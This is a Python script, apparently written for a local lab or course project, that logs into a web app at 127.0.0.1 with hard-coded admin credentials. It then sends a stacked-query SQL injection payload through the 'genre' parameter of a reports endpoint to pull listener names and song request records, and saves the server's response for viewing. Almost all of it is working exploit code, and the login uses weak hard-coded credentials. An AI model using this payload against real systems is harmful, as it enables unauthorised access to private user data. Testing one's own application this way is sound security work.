
import requests
import webbrowser
import json
import html
from pathlib import Path

BASE_URL = "http://127.0.0.1:8001"

CSRF_PATH = "/api/auth/csrf/"
LOGIN_PATH = "/api/auth/login/"
TARGET_PATH = "/api/reports/genre-details/"

USERNAME = "admin123"
PASSWORD = "admin123"

session = requests.Session()

try:
    response = session.get(BASE_URL + CSRF_PATH)
    response.raise_for_status()

    csrf_token = session.cookies.get("csrftoken")

    if not csrf_token:
        raise RuntimeError("Не удалось получить CSRF-токен.")

    response = session.post(
        BASE_URL + LOGIN_PATH,
        json={
            "username": USERNAME,
            "password": PASSWORD
        },
        headers={
            "X-CSRFToken": csrf_token,
            "Referer": BASE_URL + "/"
        }
    )

    if response.status_code != 200:
        print("Ошибка авторизации:")
        print(response.text)
        raise SystemExit

    print("Авторизация успешна!")

    payload = (
        "'; SELECT "
        "COALESCE(l.name, 'Аноним'), "
        "sr.request_comment, "
        "sr.created_at, "
        "sr.fulfilled_at, "
        "sr.status "
        "FROM song_request sr "
        "LEFT JOIN listener l "
        "ON sr.listener_id = l.listener_id "
        "LIMIT 5; --"
    )

    response = session.get(
        BASE_URL + TARGET_PATH,
        params={"genre": payload},
        timeout=10
    )

    print("\nHTTP STATUS:", response.status_code)
    print("URL:", response.url)
    print("CONTENT TYPE:", response.headers.get("Content-Type"))

    # Сохраняем исходный ответ
    content_type = response.headers.get("Content-Type", "")

    if "application/json" in content_type:
        result = json.dumps(
            response.json(),
            ensure_ascii=False,
            indent=4
        )

        Path("response.json").write_text(
            result,
            encoding="utf-8"
        )

        page = f"""
        <!DOCTYPE html>
        <html lang="ru">
        <head>
            <meta charset="UTF-8">
            <title>SQL Injection Result</title>
            <style>
                body {{
                    font-family: Consolas, monospace;
                    padding: 25px;
                }}
                pre {{
                    white-space: pre-wrap;
                    overflow-wrap: anywhere;
                }}
            </style>
        </head>
        <body>
            <h2>Ответ сервера</h2>
            <p>HTTP: {response.status_code}</p>
            <pre>{html.escape(result)}</pre>
        </body>
        </html>
        """

        Path("response.html").write_text(
            page,
            encoding="utf-8"
        )

    else:
        Path("response.html").write_text(
            response.text,
            encoding="utf-8"
        )

    print("\nПолный ответ:")
    print(response.text if "application/json" not in content_type else result)

    webbrowser.open(
        Path("response.html").resolve().as_uri()
    )

except requests.RequestException as error:
    print("Ошибка HTTP:", error)

finally:
    session.close()
